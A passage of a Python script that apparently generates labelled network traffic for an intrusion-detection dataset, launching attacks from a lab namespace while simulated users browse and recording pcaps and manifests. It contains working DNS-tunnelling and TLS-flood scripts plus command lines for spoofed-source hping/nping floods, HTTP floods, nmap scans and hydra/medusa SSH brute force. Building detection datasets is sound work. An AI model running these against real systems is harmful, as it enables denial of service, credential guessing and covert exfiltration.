for i in range(int(n)):                  # one source port for the whole tunnel
    v = int.from_bytes(os.urandom(random.randint(18, 30)), 'big'); data = ''
    while v: v, r = divmod(v, 36); data = digits[r] + data
    labels = [data[j:j + 40] for j in range(0, len(data), 40)] + ['%x' % i, 'tunnel', 'example']
    q = os.urandom(2) + b'\\x01\\x00\\x00\\x01' + b'\\0' * 6
    q += b''.join(bytes([len(x)]) + x.encode() for x in labels) + b'\\0' + struct.pack('>HH', 16, 1)
    try: s.sendto(q, (dst, 53)); s.recv(2048)
    except OSError: pass
    time.sleep(0.02 + random.random() * 0.12)
"""

TLS_KEEPALIVE = """
import socket, ssl, sys, threading
ip, dst, conns, per = sys.argv[1:]
ctx = ssl.create_default_context(); ctx.check_hostname = False; ctx.verify_mode = ssl.CERT_NONE
def worker():
    try:
        raw = socket.socket(socket.AF_INET6 if ':' in ip else socket.AF_INET); raw.settimeout(5); raw.bind((ip, 0))
        raw.connect((dst, 443)); s = ctx.wrap_socket(raw)
        for i in range(int(per)):                    # one request at a time, no pipelining
            s.sendall(b'GET /s?k=%d HTTP/1.1\\r\\nHost: lab\\r\\n\\r\\n' % i); got = b''
            while b'\\r\\n\\r\\n' not in got:
                d = s.recv(65536)
                if not d: return
                got += d
            head, _, body = got.partition(b'\\r\\n\\r\\n')
            need = int([x for x in head.split(b'\\r\\n') if x.lower().startswith(b'content-length')][0].split(b':')[1])
            while len(body) < need:
                body += s.recv(65536)
        s.close()
    except (OSError, IndexError, ValueError): pass
ts = [threading.Thread(target=worker) for _ in range(int(conns))]
[t.start() for t in ts]; [t.join(35) for t in ts]
"""
TLS_CONN_FLOOD = """
import concurrent.futures as cf, socket, ssl, sys
ip, dst, n = sys.argv[1:]
ctx = ssl.create_default_context(); ctx.check_hostname = False; ctx.verify_mode = ssl.CERT_NONE
def one(_):
    s = socket.socket(socket.AF_INET6 if ':' in ip else socket.AF_INET); s.settimeout(3)
    try: s.bind((ip, 0)); s.connect((dst, 443)); ctx.wrap_socket(s).close()
    except OSError: s.close()
with cf.ThreadPoolExecutor(20) as ex: list(ex.map(one, range(int(n))))
"""
TUNNEL_SLOW = """
import base64, os, random, socket, struct, sys, time
ip, dst, n = sys.argv[1:]
s = socket.socket(socket.AF_INET6 if ':' in ip else socket.AF_INET, socket.SOCK_DGRAM); s.settimeout(0.8); s.bind((ip, 0))
end = time.time() + 35
for i in range(int(n)):                  # one source port, about one query a second, for at most 35 s
    if time.time() > end: break
    data = base64.b32encode(os.urandom(random.randint(16, 28))).decode().rstrip('=').lower()
    labels = [data[j:j + 30] for j in range(0, len(data), 30)] + ['up', 'tunnel', 'example']
    q = os.urandom(2) + b'\\x01\\x00\\x00\\x01' + b'\\0' * 6
    q += b''.join(bytes([len(x)]) + x.encode() for x in labels) + b'\\0' + struct.pack('>HH', (1, 28, 16)[i % 3], 1)
    try: s.sendto(q, (dst, 53)); s.recv(2048)
    except OSError: pass
    time.sleep(0.4 + random.random() * 0.8)
"""
TUNNEL_MX = """
import os, random, socket, struct, sys, time
ip, dst, n = sys.argv[1:]
s = socket.socket(socket.AF_INET6 if ':' in ip else socket.AF_INET, socket.SOCK_DGRAM); s.settimeout(0.5); s.bind((ip, 0))
for i in range(int(n)):                  # one source port, hex in long labels, MX, CNAME and NULL queries
    data = os.urandom(random.randint(24, 60)).hex()
    labels = [data[j:j + 63] for j in range(0, len(data), 63)] + ['s%d' % (i % 7), 'tunnel', 'example']
    q = os.urandom(2) + b'\\x01\\x00\\x00\\x01' + b'\\0' * 6
    q += b''.join(bytes([len(x)]) + x.encode() for x in labels) + b'\\0' + struct.pack('>HH', (15, 5, 10)[i % 3], 1)
    try: s.sendto(q, (dst, 53)); s.recv(2048)
    except OSError: pass
    time.sleep(random.random() * 0.2)
"""


def attack(name, ip, rng):
    v6 = ":" in ip
    dst = rng.choice(SERVERS6 if v6 else SERVERS4)
    six = ["-6"] if v6 else []
    n = rng.randint
    words = "/tmp/words"
    nm = ["nmap", *six, "-n", "-Pn", "-e", "eth0", "-S", ip, "--max-retries", "1"]
    cmds = {
        "nmap_syn": [*nm, "-sS", f"-T{n(3, 5)}", "-p", f"1-{n(100, 600)}", dst],
        # connect scans use the system's sockets, so -S has no effect
        "nmap_connect": ["nmap", *six, "-n", "-Pn", "--max-retries", "1", "-sT", "-T4", "-p", f"1-{n(100, 400)}", dst],
        "nmap_udp": [*nm, "-sU", "-T4", "-p", f"1-{n(40, 120)}", "--host-timeout", "25s", dst],
        "nmap_slow": [*nm, "-sS", "--scan-delay", f"{n(500, 1000)}ms", "-p", f"1000-{1000 + n(20, 35)}", dst],
        "hping_syn_flood": ["hping3", "-q", "-n", "-S", "-a", ip, "-p", "80", "-i", f"u{n(1000, 5000)}", "-c",
                            str(n(800, 2500)), dst],
        "hping_udp_flood": ["hping3", "-q", "-n", "--udp", "-a", ip, "-p", str(n(2000, 9000)), "-d", str(n(20, 1200)),
                            "-i", f"u{n(1000, 5000)}", "-c", str(n(800, 2500)), dst],
        "ab_http_flood": ["ab", "-q", "-B", ip, "-n", str(n(800, 2500)), "-c", str(n(10, 60)), "-s", "5",
                          f"http://[{dst}]/s" if v6 else f"http://{dst}/s"],
        "hydra_ssh": ["hydra", *six, "-l", "labuser", "-P", words, "-t", str(n(2, 6)), "-I",
                      f"ssh://[{dst}]" if v6 else f"ssh://{dst}"],
        "dns_tunnel_b32": ["python", "-c", TUNNEL, ip, SERVERS6[0] if v6 else SERVERS4[0], str(n(150, 350)), "b32"],
        "py_random_scan": ["python", "-c", CONNECT_SCAN, ip, dst, str(n(60, 200))],
        "nping_syn_flood": ["nping", *six, "--tcp", "--flags", "syn", "-S", ip, "-p", "443", "-H", "-N", "--rate",
                            str(n(150, 500)), "-c", str(n(600, 1500)), "-g", "rand", dst],
        "slowloris": ["python", "-c", SLOWLORIS, ip, dst, str(n(60, 200))],
        "py_conn_flood": ["python", "-c", CONN_FLOOD, ip, dst, str(n(600, 1500))],
        "ssh_client_bruteforce": ["sh", "-c", "for i in $(seq 1 %d); do ssh -b %s -o StrictHostKeyChecking=no -o "
                                  "UserKnownHostsFile=/dev/null -o BatchMode=yes -o PubkeyAuthentication=no -o "
                                  "ConnectTimeout=4 user$i@%s true </dev/null; done; true" % (n(20, 40), ip, dst)],
        "dns_tunnel_hex": ["python", "-c", TUNNEL, ip, SERVERS6[0] if v6 else SERVERS4[0], str(n(150, 350)), "hex"],
        "nc_scan": ["sh", "-c", "nc -n -z -w 1 -s %s %s %d-%d; true" % (ip, dst, *(lambda a: (a, a + n(40, 120)))(n(1, 9000)))],
        "nmap_fin": [*nm, "-sF", "-T4", "-p", f"1-{n(80, 400)}", "--host-timeout", "25s", dst],
        "nping_udp_flood": ["nping", "--udp", "-S", ip, "-p", str(n(2000, 9000)), "-H", "-N", "--rate",
                            str(n(150, 500)), "-c", str(n(600, 1500)), "-g", "rand", "--data-length", str(n(20, 900)), dst],
        "curl_http_flood": ["timeout", "20", "curl", "-s", "--no-keepalive", "-H", "Connection: close", "--interface", ip, "-m", "20", "--parallel",
                            "--parallel-max", str(n(20, 80)), "-o", "/dev/null",
                            (f"http://[{dst}]" if v6 else f"http://{dst}") + f"/s?x=[1-{n(600, 1500)}]"],
        "py_slow_post": ["python", "-c", SLOW_POST, ip, dst, str(n(60, 200))],
        "paramiko_bruteforce": ["python", "-c", PARAMIKO, ip, dst, str(n(15, 35))],
        "dns_tunnel_b64": ["python", "-c", TUNNEL64, ip, SERVERS6[0] if v6 else SERVERS4[0], str(n(80, 160))],
        "nmap_xmas": [*nm, "-sX", "-T4", "-p", f"1-{n(80, 400)}", "--host-timeout", "25s", dst],
        "nmap_ack": [*nm, "-sA", "-T4", "-p", f"1-{n(100, 500)}", "--host-timeout", "25s", dst],
        "py_udp_scan": ["python", "-c", UDP_SCAN, ip, dst, str(n(60, 160))],
        "py_udp_spray": ["python", "-c", UDP_SPRAY, ip, dst, str(n(1500, 4000)), str(n(200, 600))],
        "http_keepalive_flood": ["python", "-c", KEEPALIVE_FLOOD, ip, dst, str(n(4, 12)), str(n(300, 1000))],
        "py_slow_read": ["python", "-c", SLOW_READ, ip, dst, str(n(40, 150))],
        "medusa_ssh": ["medusa", "-h", dst, "-u", "labuser", "-P", words, "-M", "ssh", "-t", str(n(2, 5)), "-f"],
        "dns_tunnel_txt": ["python", "-c", TUNNEL_TXT, ip, SERVERS6[0] if v6 else SERVERS4[0], str(n(80, 180))],
        # round 5
        "ab_keepalive_flood": ["ab", "-q", "-k", "-B", ip, "-t", "30", "-n", str(n(1500, 5000)),
                               "-c", str(n(2, 8)), "-s", "5",
                               f"http://[{dst}]/s" if v6 else f"http://{dst}/s"],
        "py_tls_keepalive_flood": ["python", "-c", TLS_KEEPALIVE, ip, dst, str(n(2, 6)), str(n(100, 400))],
        "curl_keepalive_flood": ["sh", "-c", "timeout 25 curl -s --interface %s -m 25 --parallel --parallel-max %d '%s/s?f=[1-%d]' "
                                 ">/dev/null; true" % (ip, n(3, 8), f"http://[{dst}]" if v6 else f"http://{dst}",
                                                       n(600, 2000))],
        "hping_ack_scan": ["timeout", "30", "hping3", "-n", "-A", "-a", ip, "--scan", f"1-{n(100, 500)}", dst],
        "nping_ack_scan": ["nping", "--tcp", "--flags", "ack", "-S", ip, "-p", f"1-{n(100, 400)}", "-H", "-N", "--rate",
                           str(n(100, 400)), "-c", "1", dst],
        "nmap_maimon": [*nm, "-sM", "-T4", "-p", f"1-{n(100, 500)}", "--host-timeout", "25s", dst],
        "dns_tunnel_oneport_slow": ["python", "-c", TUNNEL_SLOW, ip, SERVERS6[0] if v6 else SERVERS4[0], str(n(45, 90))],
        "dig_tunnel_fixed_port": ["sh", "-c", "for i in $(seq 1 %d); do dig +short +tries=1 +time=1 -b %s#%d @%s "
                                  "$(head -c %d /dev/urandom | od -An -tx1 | tr -d ' \\n').d$i.tunnel.example TXT; done; true"
                                  % (n(60, 120), ip, n(20000, 60000), SERVERS4[0], n(14, 24))],
        "dns_tunnel_oneport_mx": ["python", "-c", TUNNEL_MX, ip, SERVERS6[0] if v6 else SERVERS4[0], str(n(80, 160))],
        "nmap_null": [*nm, "-sN", "-T4", "-p", f"1-{n(80, 400)}", "--host-timeout", "25s", dst],
        "hping_icmp_flood": ["hping3", "-q", "-n", "--icmp", "-a", ip, "-i", f"u{n(1000, 4000)}", "-c", str(n(1000, 3000)),
                             dst],
        "py_tls_conn_flood": ["python", "-c", TLS_CONN_FLOOD, ip, dst, str(n(300, 900))],
    }
    secs = str(ENC_SECONDS)
    beat = lambda: (str(rng.choice([3, 5, 8, 12])), str(rng.choice([0, 0.1, 0.3])))  # noqa: E731
    cmds.update({
        "tls_beacon_py": ["python", "-c", TLS_BEACON, ip, dst, secs, *beat()],
        "tls_beacon_curl": ["python", "-c", CURL_BEACON, ip, dst, secs, *beat()],
        # the QUIC server replies from the first server address, so clients use that one
        "quic_beacon": ["python", "-c", QUIC_BEACON, ip, SERVERS6[0] if v6 else SERVERS4[0], secs, *beat()],
        "https_exfil_curl": ["python", "-c", CURL_EXFIL, ip, dst, secs, str(n(8, 30) * 1_000_000)],
        "tls_exfil_slow_py": ["python", "-c", SLOW_EXFIL, ip, dst, secs, "20000", str(n(40, 120) * 1000)],
        "tls_scan_nmap": [*nm, "-sT", "-p", "443", "--script", "ssl-enum-ciphers,ssl-cert", "--host-timeout",
                          f"{ENC_SECONDS}s", dst],
        "py_tls_legacy": ["python", "-c", LEGACY_TLS, ip, dst, str(n(8, 25))],
    })
    return dst, cmds[name]


ENC_SECONDS = 150      # how long each encrypted attack runs in an enc-* session


# Tools that cannot choose a source address, or have no IPv6 support
IPV4_ONLY = {"hping_syn_flood", "hping_udp_flood", "nping_syn_flood", "nping_udp_flood", "medusa_ssh", "hping_ack_scan",
             "nping_ack_scan", "hping_icmp_flood", "dig_tunnel_fixed_port"}
# (aioquic cannot bind a source address, and nmap scripts use the system's sockets)
PRIMARY_SOURCE = {"nmap_connect", "hydra_ssh", "medusa_ssh", "quic_beacon", "tls_scan_nmap"}


def main():
    sid, split, seed, seconds = sys.argv[1], sys.argv[2], int(sys.argv[3]), int(sys.argv[4])
    chosen = [a for a in sys.argv[5].split(",") if a]       # none: a session of normal traffic only
    if sid.startswith(("r3", "r4", "r5", "enc")):    # rounds 3-5 and enc also have normal activity not used before
        User.MIX = (*User.MIX, ("longpoll", 2), ("ssh_jobs", 2))
    if sid.startswith("r5"):            # round 5: normal activity that looks like its new attacks
        User.MIX = (*User.MIX, ("page_keepalive", 2), ("dns_oneport", 2))
    encrypted = sid.startswith("enc")
    if encrypted:
        User.HTTPS_UPLOADS = True
    for a in chosen:
        if ATTACKS[a][1] and split != "test":
            raise SystemExit(f"{a} is held out for test sessions")
    rng = random.Random(seed)
    net = network(rng)
    services(rng)
    quic = subprocess.Popen(["ip", "netns", "exec", "server", "python", "-c", QUIC_SERVER],
                            stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    with open("/tmp/words", "w") as f:
        f.write("\n".join(f"wrong-{rng.random()}" for _ in range(rng.randint(25, 60))))
    pcap = f"{OUT}/{sid}.pcap"
    # enc-* sessions capture 1,600 bytes per packet. Writing that straight to a shared folder dropped
    # packets, so they write to memory (/tmp is a tmpfs) with a larger buffer, and are copied at the end.
    write = f"/tmp/{sid}.pcap" if encrypted else pcap
    # the same capture settings as live monitoring, on the server side of the gateway
    # enc-* sessions keep 1,600 bytes, as live capture with NGFW_ENCRYPTED_META=1 does: a ClientHello needs it
    snap = "1600" if encrypted else "256"
    dump = subprocess.Popen(["tcpdump", "-i", "gws", "-n", "-s", snap, "-U", "-Z", "root", "-B",
                             "131072" if encrypted else "16384", "-w", write],
                            stderr=subprocess.PIPE, text=True)
    time.sleep(1.5)
    stop, log = threading.Event(), []
    users = [User(i, seed * 1000 + i, stop, log) for i in range(rng.randint(6, 12))]
    started = time.time()
    for u in users:
        u.start()
    time.sleep(3)                       # some normal traffic before the first attack
    used4, used6 = iter(ATTACK4[1:]), iter(ATTACK6[1:])
    runs = []

    def launch(i, name):
        if encrypted:       # encrypted attacks run side by side for most of the session
            wait = 5 + i * 4 + rng.random() * 3
        else:
            wait = i * max(1, (seconds - 25) / max(1, len(chosen))) + rng.random() * 2
        time.sleep(wait)
        v6 = name not in IPV4_ONLY and (seed + i) % 2 == 1
        # tools that cannot set their source always use the first address, so it is theirs alone
        ip = ((ATTACK6 if v6 else ATTACK4)[0] if name in PRIMARY_SOURCE else next(used6 if v6 else used4))
        dst, cmd = attack(name, ip, rng)
        t0 = time.time()
        code, _ = ns("attacker", cmd, timeout=ENC_SECONDS + 20 if name in ENCRYPTED else 40)
        runs.append({"tool": name, "label": ATTACKS[name][0], "held_out": ATTACKS[name][1], "src_ip": ip,
                     "dst_ip": dst, "start": t0, "end": time.time(), "exit": code})

    with cf.ThreadPoolExecutor(max(1, len(chosen))) as ex:
        list(ex.map(lambda a: launch(*a), enumerate(chosen)))
    time.sleep(max(0, seconds - (time.time() - started)))
    stop.set()
    for u in users:
        u.join(timeout=30)
    time.sleep(2)
    dump.send_signal(signal.SIGINT)
    stats = dump.communicate(timeout=10)[1]
    if write != pcap:
        shutil.copyfile(write, pcap)
        os.remove(write)
    quic.kill()
    activity = {}
    for kind, code in log:
        ok, bad = activity.get(kind, (0, 0))
        activity[kind] = (ok + (code == 0), bad + (code != 0))
    manifest = {"session": sid, "split": split, "seed": seed, "seconds": seconds, "network": net,
                "benign_sources": CLIENTS4 + CLIENTS6, "attack_sources": ATTACK4 + ATTACK6, "attacks": runs,
                "benign_activity_ok_failed": activity,
                "tcpdump": [x.strip() for x in stats.splitlines() if "packets" in x]}
    with open(f"{OUT}/{sid}.json", "w") as f:
        json.dump(manifest, f, indent=1)
    print(json.dumps({"session": sid, "bytes": os.path.getsize(pcap), "attacks": {r["tool"]: r["exit"] for r in runs},
                      "activity": activity, "tcpdump": manifest["tcpdump"], "net": net}))


if __name__ == "__main__":
    socket.setdefaulttimeout(10)
    main()
